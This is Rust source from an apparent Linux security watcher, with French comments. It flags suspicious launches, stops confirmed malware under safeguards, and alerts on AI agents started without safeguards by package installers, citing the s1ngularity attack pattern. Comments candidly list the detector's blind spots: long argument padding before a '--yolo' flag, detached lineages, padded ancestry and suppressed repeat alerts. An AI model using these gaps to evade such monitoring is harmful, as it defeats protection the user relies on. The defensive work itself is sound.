/// memfd ; alors ses enfants lus (`Lu::enfants`, illisibles : il en a peut-être) en font un porteur
/// (`Table::lancement`), et son départ tenu est noté pour la revue des racines (`encore`, après un oubli).
fn porter_lancement(
    table: &mut Table,
    pid: u32,
    lu: Lu,
    est_moi: &dyn Fn(u32, Option<&str>) -> bool,
    encore: &dyn Fn(u32, Option<u64>) -> bool,
) -> Lance {
    let Lu { tenu, enfants, lecture } = lu;
    let en_marche = match &lecture {
        Lecture::Complet(p) | Lecture::NomSeul(p) => Some(p),
        Lecture::Parti | Lecture::NonLu => None,
    };
    let le_mien = en_marche
        .filter(|p| p.chemin.is_some())
        .is_some_and(|p| est_moi(pid, p.chemin.as_deref()));
    let enfants_vus = le_mien && enfants.is_none_or(|e| !e.is_empty());
    table.lancement(pid, en_marche, le_mien, enfants_vus, &vivant);
    if le_mien {
        table.noter_debut(pid, tenu.as_ref().map(|t| t.debut));
    }
    table.revoir_les_racines(encore);
    // Les ancêtres ne servent qu'au jugement d'un agent d'IA qui a quelque chose à juger (un drapeau, ou des
    // arguments lus en partie) : copiés pour lui seul, maintenant que leurs fiches existent encore, et seuls ceux-là
    // sont débités de la rafale. Un agent sans drapeau, lu en entier, ne coûte qu'un lancement : huit d'entre eux
    // dans la seconde ne rendent plus le veilleur aveugle aux lancements suivants.
    let ancetres = match &lecture {
        Lecture::Complet(p) if agent_a_juger(p) => table.ancetres(pid),
        _ => Vec::new(),
    };
    Lance {
        pid,
        parent: en_marche.and_then(|p| p.parent).or_else(|| table.parent(pid)),
        lignee: table.lignee(pid),
        relectures: ancetres.len().min(ANCETRES_RELUS_MAX),
        ancetres,
        de_vanguard: table.de_vanguard(pid),
        lecture,
        tenu,
    }
}

/// La revue d'une racine après un oubli (`Table::revoir_les_racines`) : le même processus qu'à sa reconnaissance
/// (même départ, lu dans /proc), et toujours ce Vanguard par son image. Départ inconnu : pas revu, un porteur.
fn toujours_vanguard(pid: u32, debut: Option<u64>) -> bool {
    debut.is_some()
        && crate::socle::processus::debut(pid) == debut
        && (pid == std::process::id() || crate::protection::cle::soi::Soi::courant().meme_image(pid))
}

// ───────────────────────────── Jugement, sans règle nouvelle ─────────────────────────────

/// Une alerte du veilleur, prête à noter : sa clé (pour ne pas la redire), si elle est grave (notifiée), son genre au
/// tableau de bord, son titre et son texte.
#[derive(Debug, PartialEq, Eq)]
struct Alerte {
    cle: String,
    grave: bool,
    genre: Genre,
    titre: String,
    texte: String,
}

/// Un programme lancé, jugé comme au bilan (COM-PRG-001). Celui qui n'a laissé que son nom court se juge sur ce nom
/// (un outil offensif connu ressort), et c'est dit ; celui qui est parti avant lecture ou n'a pas été lu n'est jamais
/// jugé.
fn juger_lance(l: &Lance) -> Option<Alerte> {
    if l.de_vanguard {
        return None;
    }
    let (p, nom_seul) = match &l.lecture {
        Lecture::Complet(p) => (p, false),
        Lecture::NomSeul(p) => (p, true),
        Lecture::Parti | Lecture::NonLu => return None,
    };
    let s = chasse::juger_programme(p, Os::Linux)?;
    let lignee = lignee_montree(&l.lignee);
    let nom_seul = if nom_seul {
        tr!(
            " Nom court du noyau seulement (programme terminé avant lecture).",
            " Kernel short name only (program finished before it could be read)."
        )
    } else {
        ""
    };
    Some(Alerte {
        // raccourci : la clé d'un signe ne lie que le chemin (ou le nom court), pas le contenu ni le script : déclarer
        // normal « commande qui télécharge » pour /usr/bin/bash le tait pour tout bash 90 jours (alerte seulement,
        // rien n'est arrêté sur un signe). Même défaut que le rançongiciel (ES-1), laissé : hacher chaque lancement
        // signalé coûterait sous une rafale. À lier à l'empreinte et au script comme `objet_rancon` au lot qui suit.
        cle: format!("{}|{}", s.raison, p.chemin.as_deref().unwrap_or(&p.nom)),
        grave: s.niveau == Niveau::Eleve,
        genre: Genre::Veilleur,
        titre: tr!(
            "Vanguard : programme suspect lancé",
            "Vanguard: suspicious program started"
        )
        .to_string(),
        texte: trf!(
            "{} ; lignée : {lignee} ; vu au lancement par le veilleur.{nom_seul} Ne rien arrêter à la hâte : vanguard depanner traces garde ses traces, puis Dépanner › Après une infection s'il n'est pas à vous.",
            "{}; lineage: {lignee}; seen at start by the watcher.{nom_seul} Do not stop anything in a hurry: vanguard depanner traces keeps its traces, then Troubleshoot › After an infection if it is not yours.",
            chasse::montrer(p, &s)
        ),
    })
}

/// Ce que donne le jugement d'un programme lancé.
#[derive(Debug, PartialEq, Eq)]
enum Juge {
    /// Une alerte, rien d'arrêté (COM-PRG-001, outil offensif connu).
    Alerte(Alerte),
    /// Certain par l'inode qu'il a lancé (P10, P23) : arrêté si tout le permet (`decider`), sinon une alerte. Avec
    /// l'empreinte de cet inode (`None` : pas lue), à laquelle se lie un choix « normal » de son alerte.
    Certain(crate::protection::sources::Certitude, Option<[u8; 32]>),
}

/// Un programme lancé, jugé par la voie unique des sources de menaces (`protection::sources`) : d'abord ce qu'il a
/// VRAIMENT lancé (l'inode tenu, jamais le chemin relu : un fichier remis à sa place ne fait juger ni arrêter un autre
/// programme), certain par son empreinte (MalwareBazaar, les dernières 48 heures : la liste complète ne tient pas
/// dans la mémoire du service) ou par la marque d'essai ; puis les signes de COM-PRG-001.
fn juger_lance_avec(l: &Lance, fichiers: &mut crate::protection::sources::Fichiers) -> Option<Juge> {
    if !l.de_vanguard
        && let Lecture::Complet(_) = &l.lecture
        && let Some(tenu) = &l.tenu
        && let (Some(c), empreinte) = fichiers.juger_tenu_avec_empreinte(tenu)
        // La personne a fait confiance à ce fichier précis (P5 : confirmation tapée, liée à son empreinte, 90 jours) :
        // jugé comme un autre programme, jamais arrêté comme certain.
        && !empreinte.is_some_and(|e| crate::protection::blocage::confiance_accordee(&e))
    {
        return Some(Juge::Certain(c, empreinte));
    }
    juger_lance(l).map(Juge::Alerte)
}

/// Un programme que la personne a demandé de surveiller de plus près (`blocage::surveiller`, 7 jours) : une alerte
/// quand il se lance (au plus une par heure : `cle_du_debit`), notifiée avec `vanguard alerte <id>`, reconnue par son
/// chemin ou par l'empreinte de l'inode lancé. Rien n'est arrêté.
fn surveille_de_pres(
    etat: &mut Etat,
    debit: &mut Debit,
    l: &Lance,
    fichiers: &mut crate::protection::sources::Fichiers,
) -> Option<Alerte> {
    if l.de_vanguard {
        return None;
    }
    let Lecture::Complet(p) = &l.lecture else { return None };
    // Seules les lectures réussies sont en cache. Une erreur peut être passagère.
    let empreinte = l.tenu.as_ref().and_then(|t| fichiers.juger_tenu_avec_empreinte(t).1);
    let s = match crate::protection::blocage::surveiller::designe_par(p.chemin.as_deref(), empreinte.as_ref()) {
        Ok(s) => s?,
        Err(raison) => {
            // Un défaut de protection ne peut pas être déclaré normal. Garder l’alerte du lancement.
            let titre = tr!(
                "Vanguard : surveillance rapprochée indisponible",
                "Vanguard: close watch unavailable"
            );
            match debit.decider("surveillance-indisponible", true, maintenant()) {
                Decision::Noter { notifier: true } => {
                    crate::reseau::surveillance::alerter(Genre::Veilleur, titre, raison);
                }
                Decision::Noter { notifier: false } => tableau::noter_alerte(Genre::Veilleur, titre, raison),
                Decision::Repete => {}
                Decision::Taire => etat.tus = etat.tus.saturating_add(1),
            }
            return None;
        }
    };
    // Sans chemin, le nom que s'est donné le programme : montré sans guillemet ni parenthèse à lui (9e passe).
    let montre = p.chemin.clone().unwrap_or_else(|| chasse::nom_montre(&p.nom));
    let (cle, titre, texte) = crate::protection::blocage::surveiller::alerte(&s, l.pid, &montre);
    Some(Alerte {
        cle,
        grave: true,
        genre: Genre::Veilleur,
        titre: titre.to_string(),
        texte,
    })
}

/// Un lancement lu qui est un agent de la table avec quelque chose à juger : un drapeau « tout permettre »
/// (`lancement::juger`), ou des arguments lus en partie (`lancement::non_verifie`). Le même test que la tête de
/// `juger_agent`.
fn agent_a_juger(p: &EnMarche) -> bool {
    use crate::machine::agents_ia::lancement::{self, Processus};
    let a = chasse::argv_de(p);
    let lance = Processus {
        nom: &p.nom,
        chemin: p.chemin.as_deref(),
        argv: &a.args,
        etat: a.etat,
    };
    lancement::juger(lance, &[]).is_some() || lancement::non_verifie(lance).is_some()
}

/// Au plus tant d'ancêtres relus dans /proc pour juger un agent (autant que la table en remonte, `CHAINE_MAX`) : les
/// autres comptent par le nom que la table leur connaît, et la lignée est dite non lue en entier.
const ANCETRES_RELUS_MAX: usize = CHAINE_MAX;

/// Un ancêtre relu dans /proc : ce qui est lu, et son départ (`processus::debut`), le même avant et après la lecture.
#[derive(Debug, Clone)]
struct Relu {
    p: EnMarche,
    debut: u64,
}

/// Le début de la clé d'une alerte d'agent d'IA.
const AGENT: &str = "agent|";

/// Ce qui suit ce séparateur dans la clé d'une alerte d'agent (`AGENT`) ne compte que pour le débit (`noter`) :
/// l'alerte déclarée normale l'est sans lui. Une alerte grave d'agent y met le numéro et le départ de son installeur :
/// une alerte n'en cache pas une autre, d'un autre installeur, pendant six heures ; mais « claude sous npx », déclaré
/// normal par la personne, se tait sous chaque npx sans autre installeur dans la lignée, et claude sous pip, ou sous
/// pip puis npx, alerte toujours (la clé des normales nomme tous les installeurs). Une lignée non lue y met sa cause ;
/// sa clé des normales ne nomme alors aucun installeur, et elle ne se déclare jamais normale
/// (`normales::jamais_normale`).
const POUR_LE_DEBIT: &str = "|@";

/// COM-AGT-007 au lancement : un agent de la table lancé avec un drapeau « tout permettre », jugé par la même
/// fonction que le bilan (`agents_ia::lancement::juger`). Alerte (notifiée) si un installeur est dans sa lignée,
/// information (au journal seulement) sinon ; un agent sans drapeau vu dont les arguments ne se lisent pas en entier
/// est dit « non vérifié » : une alerte si un installeur est dans sa lignée (un long texte avant le drapeau suffirait à
/// le cacher), une information sinon. Une lignée qui n'a pas pu être lue jusqu'au bout (plus de `CHAINE_MAX`
/// ancêtres, ou relectures retenues par la rafale) n'est jamais « aucun installeur vu » : un agent à drapeau, ou aux
/// arguments non vérifiés, y fait une alerte « non vérifiée ». Rien n'est arrêté ni gelé.
/// raccourci : les arguments sont lus sur 16 Kio (`CMDLINE_LU`) ; un interpréteur dont le script est au-delà (un long
/// texte avant lui : « node --title=<17 Kio> …/gemini.js --yolo ») n'est pas reconnu comme agent au lancement, et
/// rien n'est dit. Le bilan le voit (2 Mio, `chasse::argv_au_bilan`) ; relire 2 Mio à chaque lancement coupé
/// coûterait trop sous une rafale. À améliorer avec un budget de relectures longues à part.
///
/// Les ancêtres (`Lance::relectures` au plus) sont relus dans /proc (`relire` : exe, cmdline et status, son départ lu
/// avant et après) seulement pour un agent avec un drapeau ou des arguments lus en partie, et ne comptent par ce qui
/// est relu que s'ils sont nés avant l'agent (`debut_lance`) et chacun avant celui qu'il a lancé : un numéro repris par
/// un processus plus jeune n'est pas l'ancêtre. Un ancêtre qui a changé de nom (un titre réécrit) reste le même
/// processus. Départ de l'agent inconnu : seul un ancêtre qui porte encore le nom de la table compte par ce qui est
/// relu. Sinon, parti ou plus loin, il compte par ce nom.
/// raccourci : un numéro repris par un processus né avant l'agent (le vrai ancêtre parti, le numéro aussitôt reporté
/// à un aîné) passe ; le noyau ne donne rien de plus sans pidfd tenu à chaque lancement.
#[allow(clippy::too_many_lines)] // un seul jugement, ses six issues et leurs textes FR/EN côte à côte
fn juger_agent(l: &Lance, debut_lance: Option<u64>, relire: &dyn Fn(u32) -> Option<Relu>) -> Option<Alerte> {
    use crate::machine::agents_ia::lancement::{self, Argv, Processus};
    if l.de_vanguard {
        return None;
    }
    let Lecture::Complet(p) = &l.lecture else { return None };
    // Rien à juger (pas un agent, ou lu en entier sans drapeau) : aucun ancêtre relu.
    if !agent_a_juger(p) {
        return None;
    }
    let ses_argv = chasse::argv_de(p);
    let lance = Processus {
        nom: &p.nom,
        chemin: p.chemin.as_deref(),
        argv: &ses_argv.args,
        etat: ses_argv.etat,
    };
    let relus_max = l.relectures.min(ANCETRES_RELUS_MAX);
    let mut borne = debut_lance;
    let relus: Vec<(String, Option<String>, Argv, Option<u64>)> = l
        .ancetres
        .iter()
        .enumerate()
        .map(|(k, (pid, nom))| {
            let relu = (k < relus_max)
                .then(|| relire(*pid))
                .flatten()
                .filter(|r| borne.map_or(r.p.nom == *nom, |b| r.debut <= b));
            match relu {
                Some(r) => {
                    borne = Some(r.debut);
                    let a = chasse::argv_de(&r.p);
                    (r.p.nom, r.p.chemin, a, Some(r.debut))
                }
                None => (nom.clone(), None, Argv::default(), None),
            }
        })
        .collect();
    let ancetres: Vec<Processus> = relus
        .iter()
        .map(|(nom, chemin, a, _)| Processus {
            nom,
            chemin: chemin.as_deref(),
            argv: &a.args,
            etat: a.etat,
        })
        .collect();
    // La lignée lue jusqu'au bout : chaque ancêtre relu, et la table remontée jusqu'à init (ou moins de `CHAINE_MAX`).
    // raccourci : une lignée arrêtée sur une fiche manquante de la table (éviction, course), pendant des pertes
    // d'événements, ou un ancêtre dont la relecture a échoué (il compte alors par son nom) passe pour lue en entier ;
    // un installeur au-dessus n'est pas vu, sans que ce soit dit. À améliorer au lot AG-2, après avoir vérifié sur une
    // vraie session que la lignée ordinaire arrive bien à init.
    let non_relus = l.ancetres.len().saturating_sub(relus_max);
    let tronquee = l.ancetres.len() >= CHAINE_MAX && l.ancetres.last().is_some_and(|(pid, _)| *pid != 1);
    let lignee_entiere = non_relus == 0 && !tronquee;
    // La cause d'une lignée non lue, pour le texte et pour le débit (une alerte par agent et par cause en 6 heures,
    // pas une par lancement) : trop longue, ou la rafale a retenu les relectures.
    // raccourci : un 2e lancement du même agent pour la même cause dans les 6 heures (`Decision::Repete`) n'est ni
    // noté ni compté au résumé : seule la première alerte est dite, et un paquet piégé lancé après un agent ordinaire
    // de même cause ne laisse aucune trace. À améliorer au lot AG-2 : par cause et par heure, comme `rapprochee|`
    // (`cle_du_debit`).
    let cause = if tronquee { "longue" } else { "rafale" };
    let pas_lue = || {
        let mut texte = trf!(
            " Lignée non lue en entier ({} ancêtre(s) remonté(s), {non_relus} non relu(s)) : un installeur plus haut n'est pas vérifié.",
            " Lineage not read in full ({} ancestor(s) followed, {non_relus} not reread): an installer higher up is not checked.",
            l.ancetres.len()
        );
        texte.push_str(if tronquee {
            tr!(
                " Une lignée aussi longue n'est pas ordinaire : un paquet piégé peut l'allonger exprès pour cacher son installeur.",
                " Such a long lineage is not ordinary: a booby-trapped package can lengthen it on purpose to hide its installer."
            )
        } else {
            tr!(
                " Trop de lancements à la fois : les ancêtres comptent par leur nom seulement.",
                " Too many starts at once: the ancestors count by their name only."
            )
        });
        texte
    };
    let lignee = lignee_montree(&l.lignee);
    let nom = chasse::nom_montre(&p.nom);
    // La clé du débit d'un installeur : son numéro et son départ, après `POUR_LE_DEBIT`.
    let installeur_vu = |k: usize| {
        let pid = l.ancetres.get(k).map_or(0, |(pid, _)| *pid);
        let debut = relus
            .get(k)
            .and_then(|r| r.3)
            .map_or_else(|| "-".to_string(), |d| d.to_string());
        format!("{POUR_LE_DEBIT}{pid}-{debut}")
    };
    // La clé des normales d'un agent sous installeur nomme TOUS les installeurs lus dans sa lignée (« npx+pip ») :
    // « claude sous npx », déclaré normal, ne tait pas claude sous pip puis npx.
    let installeurs = lancement::installeurs_dans(&ancetres).join("+");
    let Some(j) = lancement::juger(lance, &ancetres) else {
        let (agent, etat) = lancement::non_verifie(lance)?;
        let pourquoi = chasse::pourquoi_non_lu(etat, lancement::CMDLINE_MAX);
        // Un long texte avant le drapeau ne cache que des arguments coupés ; vides ou réécrits, ils sont illisibles.
        let cache = if etat == lancement::EtatArgv::Coupe {
            tr!(
                " Un long texte placé avant le drapeau suffit à le cacher.",
                " A long text placed before the flag is enough to hide it."
            )
        } else {
            tr!(
                " Arguments illisibles : drapeaux non vérifiés.",
                " Arguments unreadable: flags not checked."
            )
        };
        if let Some((k, installeur)) = lancement::installeur_dans(&ancetres) {
            return Some(Alerte {
                cle: format!("{AGENT}{}|{installeurs}|non-verifie{}", agent.nom, installeur_vu(k)),
                grave: true,
                genre: Genre::Veilleur,
                titre: tr!(
                    "Vanguard : agent d'IA lancé par un installeur, arguments non vérifiés",
                    "Vanguard: AI agent started by an installer, arguments not checked"
                )
                .to_string(),
                texte: trf!(
                    "« {nom} » (PID {}) : {}, lancé par {installeur}, {pourquoi} : ses drapeaux ne sont pas vérifiés ; lignée : {lignee} ; vu au lancement par le veilleur. Sous un installeur, c'est la forme de l'attaque s1ngularity.{cache} Ne rien arrêter à la hâte : vanguard depanner traces garde ses traces.",
                    "“{nom}” (PID {}): {}, started by {installeur}, {pourquoi}: its flags are not checked; lineage: {lignee}; seen at start by the watcher. Under an installer, this is the shape of the s1ngularity attack.{cache} Do not stop anything in a hurry: vanguard depanner traces keeps its traces.",
                    l.pid,
                    agent.nom
                ),
            });
        }
        let mut texte = trf!(
            "« {nom} » (PID {}) : {}, {pourquoi} : ses drapeaux ne sont pas vérifiés ; lignée : {lignee} ; vu au lancement par le veilleur.",
            "“{nom}” (PID {}): {}, {pourquoi}: its flags are not checked; lineage: {lignee}; seen at start by the watcher.",
            l.pid,
            agent.nom
        );
        if lignee_entiere {
            return Some(Alerte {
                cle: format!("{AGENT}{}|non-verifie", agent.nom),
                grave: false,
                genre: Genre::Veilleur,
                titre: tr!(
                    "Vanguard : agent d'IA aux arguments non vérifiés",
                    "Vanguard: AI agent with unchecked arguments"
                )
                .to_string(),
                texte,
            });
        }
        // Arguments ET lignée non lus : deux inconnues ne pèsent jamais moins qu'une seule (chacune seule alerte).
        texte.push_str(&pas_lue());
        texte.push_str(cache);
        return Some(Alerte {
            cle: format!("{AGENT}{}|non-verifie|lignee-non-lue{POUR_LE_DEBIT}{cause}", agent.nom),
            grave: true,
            genre: Genre::Veilleur,
            titre: tr!(
                "Vanguard : agent d'IA, arguments et lignée non vérifiés",
                "Vanguard: AI agent, arguments and lineage not checked"
            )
            .to_string(),
            texte,
        });
    };
    let drapeau = j.drapeau.texte();
    let (cle, grave, titre, texte) = match (j.installeur, j.rang_installeur) {
        (Some(installeur), Some(k)) => (
            // Grave : la clé des normales nomme l'agent et les installeurs de la lignée ; celle du débit, le plus
            // proche lui-même.
            format!("{AGENT}{}|{installeurs}{}", j.agent.nom, installeur_vu(k)),
            true,
            tr!(
                "Vanguard : agent d'IA lancé sans garde-fou par un installeur",
                "Vanguard: AI agent started without safeguards by an installer"
            ),
            trf!(
                "« {nom} » (PID {}) : {} avec {drapeau}, sous {installeur} ; lignée : {lignee} ; vu au lancement par le veilleur. C'est la forme de l'attaque s1ngularity : un paquet piégé qui fait fouiller l'ordinateur par l'agent. Ne rien arrêter à la hâte : vanguard depanner traces garde ses traces.",
                "“{nom}” (PID {}): {} with {drapeau}, under {installeur}; lineage: {lignee}; seen at start by the watcher. This is the shape of the s1ngularity attack: a booby-trapped package having the agent search the computer. Do not stop anything in a hurry: vanguard depanner traces keeps its traces.",
                l.pid,
                j.agent.nom
            ),
        ),
        _ if !lignee_entiere => (
            format!("{AGENT}{}|lignee-non-lue{POUR_LE_DEBIT}{cause}", j.agent.nom),
            true,
            tr!(
                "Vanguard : agent d'IA lancé sans garde-fou, lignée non vérifiée",
                "Vanguard: AI agent started without safeguards, lineage not checked"
            ),
            trf!(
                "« {nom} » (PID {}) : {} avec {drapeau}, aucun installeur vu dans ce qui a été lu ; lignée : {lignee} ; vu au lancement par le veilleur.{}",
                "“{nom}” (PID {}): {} with {drapeau}, no installer seen in what was read; lineage: {lignee}; seen at start by the watcher.{}",
                l.pid,
                j.agent.nom,
                pas_lue()
            ),
        ),
        _ => (
            format!("{AGENT}{}|-", j.agent.nom),
            false,
            tr!(
                "Vanguard : agent d'IA lancé sans garde-fou",
                "Vanguard: AI agent started without safeguards"
            ),
            trf!(
                "« {nom} » (PID {}) : {} avec {drapeau}, aucun installeur vu dans sa lignée ; lignée : {lignee} ; vu au lancement par le veilleur. Il agit sans rien demander. Une lignée coupée (&, setsid, nohup, systemd-run, cron) ne montre plus l'installeur.",
                "“{nom}” (PID {}): {} with {drapeau}, no installer seen in its lineage; lineage: {lignee}; seen at start by the watcher. It acts without asking anything. A cut lineage (&, setsid, nohup, systemd-run, cron) no longer shows the installer.",
                l.pid,
                j.agent.nom
            ),
        ),
    };
    Some(Alerte {
        cle,
        grave,
        genre: Genre::Veilleur,
        titre: titre.to_string(),
        texte,
    })
}

/// `juger_agent` sur ce qui est lu de /proc à l'instant : le départ de l'agent (tenu, sinon relu), les ancêtres par
/// `lire_proc` entre deux lectures de leur départ.
fn juger_agent_lu(l: &Lance) -> Option<Alerte> {
    use crate::socle::processus::debut;
    let debut_lance = l.tenu.as_ref().map(|t| t.debut).or_else(|| debut(l.pid));
    juger_agent(l, debut_lance, &|pid| {
        let avant = debut(pid)?;
        let Lecture::Complet(p) = lire_proc(pid) else {
            return None;
        };
        (debut(pid)? == avant).then_some(Relu { p, debut: avant })
    })
}

// ───────────────────────────── Arrêt du certain au lancement ─────────────────────────────

/// Pourquoi un programme certain n'est pas arrêté par le veilleur : une alerte à la place.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Exception {
    /// Un programme du système (P11) : une liste d'empreintes forgée ne doit jamais pouvoir casser l'ordinateur.
    Systeme,
    /// Un processus critique (noyau, init, session, terminal, compositeur) ou Vanguard.
    Critique,
    /// Un outil d'accès à distance pendant une session, ou ce qui descend d'une session à distance : on ne coupe
    /// jamais quelqu'un qui aide (ou la personne elle-même, à distance).
    Session,
    /// D'un autre compte, ou setuid : le veilleur, sans droits, ne l'arrête pas ; « Bloquer » le fait, avec les droits.
    /// En défense : un tel processus ne se tient pratiquement pas (/proc ne l'ouvre pas sans droits), il n'est alors
    /// pas lu du tout.
    AutreCompte,
    /// Le fichier n'est pas un fichier du compte posé dans ses dossiers (le dossier personnel, ou un dossier
    /// temporaire) : à un autre compte ou à root (un paquet), hors de ces dossiers (/opt, /usr/local, /nix), ou dans
    /// un dossier d'installation du compte (Steam, Flatpak, Snap, Lutris, Bottles, un AppImage monté). Sans base de
    /// paquets, une empreinte de MalwareBazaar fausse (les soumissions sont communautaires) ne doit jamais faire
    /// arrêter un programme installé : une alerte seulement.
    HorsDuCompte,
    /// La personne n'a pas accepté que le veilleur arrête (ou son accord ne peut pas être cru).
    PasDAccord,
    /// La protection active n'arrête rien toute seule (coupée, en pause, Vanguard en administrateur, ou Programmes
    /// pas en automatique).
    PasPermis,
    /// Le chemin du programme ne se lit pas : rien ne s'arrête à l'aveugle.
    SansChemin,
}

/// Ce que la décision regarde, lu au moment du jugement (`faits_de`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
#[allow(clippy::struct_excessive_bools)] // des faits lus, chacun pour lui-même ; `decider` les ordonne
struct Faits {
    du_compte: bool,
    /// Le fichier lancé est au compte et dans ses dossiers (`place_du_compte`).
    place_du_compte: bool,
    systeme: bool,
    critique: bool,
    session: bool,
    accord: bool,
    permis: bool,
}

/// Arrêter (`Ok`), ou pourquoi pas. Les garde-fous d'abord : jamais arrêté, quels que soient l'accord et les réglages ;
/// puis le compte et la place du fichier ; puis l'accord et la protection active, qui ne font que permettre.
fn decider(f: Faits) -> Result<(), Exception> {
    if f.systeme {
        Err(Exception::Systeme)
    } else if f.critique {
        Err(Exception::Critique)
    } else if f.session {
        Err(Exception::Session)
    } else if !f.du_compte {
        Err(Exception::AutreCompte)
    } else if !f.place_du_compte {
        Err(Exception::HorsDuCompte)
    } else if !f.accord {
        Err(Exception::PasDAccord)
    } else if !f.permis {
        Err(Exception::PasPermis)
    } else {
        Ok(())
    }
}

/// Les faits du programme lancé `pid` (`nom`, `chemin`), lus maintenant : ses comptes (tenus au lancement), les
/// garde-fous du blocage, l'accord noté et la protection active.
fn faits_de(pid: u32, nom: &str, chemin: &str, tenu: &crate::socle::processus::Tenu) -> Faits {
    use crate::protection::blocage::{self, gardes};
    use std::os::unix::fs::MetadataExt;
    let sessions = gardes::sessions_a_distance();
    let acces_a_distance = gardes::programme_de_session(nom) || gardes::programme_de_session(chemin);
    // Le propriétaire de l'inode lancé (pas du fichier relu au chemin) ; illisible : pas « du compte ».
    let proprietaire = tenu.exe().metadata().map_or(u32::MAX, |m| m.uid());
    let maison = crate::socle::personnel::dossier_personnel().map(|m| std::fs::canonicalize(&m).unwrap_or(m));
    #[cfg(test)]
    let essais = std::fs::canonicalize(crate::essais::temporaire()).ok();
    #[cfg(not(test))]
    let essais: Option<PathBuf> = None;
    Faits {
        du_compte: tenu.du_compte,
        place_du_compte: place_du_compte(
            std::path::Path::new(chemin),
            proprietaire,
            crate::socle::uid(),
            maison.as_deref(),
            essais.as_deref(),
        ),
        systeme: gardes::dossier_systeme(chemin, Os::Linux),
        critique: blocage::processus_gelable(pid, nom, Some(chemin), &HashSet::new()).is_some(),
        session: (acces_a_distance && !gardes::aucune_session(sessions.as_ref()))
            || gardes::lignee_de_session(pid, sessions.as_ref()).is_some(),
        accord: arret_voulu(),
        permis: blocage::arret_automatique_programmes_permis(),
    }
}

/// Dossiers d'installation dans le dossier personnel : des programmes installés (jeux, applications), pas posés
/// par un téléchargement. Un faux positif d'une liste d'empreintes y arrêterait un programme légitime.
const INSTALLES_DU_COMPTE: &[&str] = &[
    ".local/share/Steam",
    ".steam",
    ".var/app",
    ".local/share/flatpak",
    "snap",
    ".local/share/lutris",
    ".local/share/bottles",
];

/// Le fichier lancé `chemin` (appartenant au compte `proprietaire`) est-il un fichier du compte `uid`, posé dans ses
/// dossiers : le dossier personnel `maison` (hors des dossiers d'installation), /tmp, /var/tmp, /dev/shm ou
/// `/run/user/<uid>` (hors d'un AppImage monté, /tmp/.mount_…) ? `essais` : le dossier des essais, sous les essais
/// seulement. Tout le reste (root, un autre compte, /opt, /usr/local, /nix, Flatpak, Steam) n'est jamais arrêté tout
/// seul : sans base de paquets, c'est le plus prudent.
fn place_du_compte(
    chemin: &std::path::Path,
    proprietaire: u32,
    uid: u32,
    maison: Option<&std::path::Path>,
    essais: Option<&std::path::Path>,
) -> bool {
    use std::path::{Component, Path};
    if proprietaire != uid
        || !chemin.is_absolute()
        || chemin
            .components()
            .any(|c| matches!(c, Component::ParentDir | Component::CurDir))
    {
        return false;
    }
    if essais.is_some_and(|e| chemin.starts_with(e)) {
        return true;
    }
    if let Some(m) = maison
        && m.is_absolute()
        && m != Path::new("/")
        && let Ok(dedans) = chemin.strip_prefix(m)
    {
        return !INSTALLES_DU_COMPTE.iter().any(|i| dedans.starts_with(i));
    }
    let run_user = PathBuf::from(format!("/run/user/{uid}"));
    let temporaires = [
        Path::new("/tmp"),
        Path::new("/var/tmp"),
        Path::new("/dev/shm"),
        run_user.as_path(),
    ];
    temporaires.iter().any(|t| {
        chemin.strip_prefix(t).is_ok_and(|reste| {
            !reste
                .components()
                .next()
                .is_some_and(|c| c.as_os_str().to_string_lossy().starts_with(".mount_"))
        })
    })
}

/// L'inode lancé (périphérique, numéro) ; `None` : illisible.
fn inode_tenu(tenu: &crate::socle::processus::Tenu) -> Option<(u64, u64)> {
    use std::os::unix::fs::MetadataExt;
    tenu.exe().metadata().ok().map(|m| (m.dev(), m.ino()))
}

/// Le chemin désigne-t-il encore l'inode lancé ? Sinon (effacé, ou un autre fichier mis à sa place), le fichier qui
/// est là n'est pas celui qui a été jugé : il n'est jamais mis en quarantaine.
fn meme_inode(chemin: &str, tenu: &crate::socle::processus::Tenu) -> bool {
    inode_tenu(tenu).is_some_and(|i| reponse::fichier_tenu(std::path::Path::new(chemin), i))
}

/// Le processus tourne-t-il encore le programme tenu ? Même départ (pas un numéro repris) et même inode lancé (pas
/// un autre `exec` depuis le jugement).
fn toujours_le_meme(tenu: &crate::socle::processus::Tenu) -> bool {
    use std::os::unix::fs::MetadataExt;
    let Some(maintenant) = crate::socle::processus::tenir(tenu.pid) else {
        return false;
    };
    match (maintenant.exe().metadata(), tenu.exe().metadata()) {
        (Ok(a), Ok(b)) => maintenant.debut == tenu.debut && (a.dev(), a.ino()) == (b.dev(), b.ino()),
        _ => false,
    }
}

/// Sous les essais, seul un programme du dossier des essais peut être gelé ou arrêté : un essai ne doit jamais
/// toucher un autre programme de l'ordinateur, même par une erreur du jugement. Le dossier tel que le noyau le
/// nomme (/proc/<pid>/exe : sans lien symbolique), le dossier de compilation pouvant en être un.
#[cfg(test)]
fn arret_permis_en_essai(chemin: &str) -> bool {
    let Ok(dossier) = std::fs::canonicalize(crate::essais::temporaire()) else {
        return false;
    };
    let c = std::path::Path::new(chemin);
    !chemin.contains("/../") && c.is_absolute() && c.starts_with(dossier)
}

/// Les copies du même inode visibles dans le compte. Un programme d'un autre compte n'est pas
/// candidat. Une entrée manquante ou illisible laisse le relevé partiel, sans perdre ses voisins.
fn copies_dans(proc: &std::path::Path, inode: (u64, u64), uid: u32) -> (Vec<reponse::Membre>, bool) {
    use std::os::unix::fs::MetadataExt;
    let Some((pids, mut partiel)) = crate::socle::processus::pids_avec_reserve(proc) else {
        return (Vec::new(), true);
    };
    let mut copies = Vec::new();
    for pid in pids {
        let dossier = proc.join(pid.to_string());
        let exe = dossier.join("exe");
        let meta = std::fs::metadata(&exe);
        if meta.as_ref().is_ok_and(|m| (m.dev(), m.ino()) != inode) {
            continue;
        }
        let compte = crate::socle::lire_texte(dossier.join("status"))
            .ok()
            .and_then(|s| crate::socle::processus::appartenance_au_compte(&s, uid));
        if compte == Some(false) {
            continue;
        }
        if pid == 0 || compte.is_none() || meta.is_err() {
            partiel = true;
            continue;
        }
        let (Ok(nom), Ok(chemin)) = (crate::socle::lire_texte(dossier.join("comm")), std::fs::read_link(exe)) else {
            partiel = true;
            continue;
        };
        let nom = nom.trim_end_matches('\n');
        if nom.is_empty() {
            partiel = true;
            continue;
        }
        copies.push((pid, nom.to_string(), Some(chemin)));
    }
    (copies, partiel)
}

/// Les passes de recherche ne prouvent pas que toutes les copies ont pu être arrêtées.
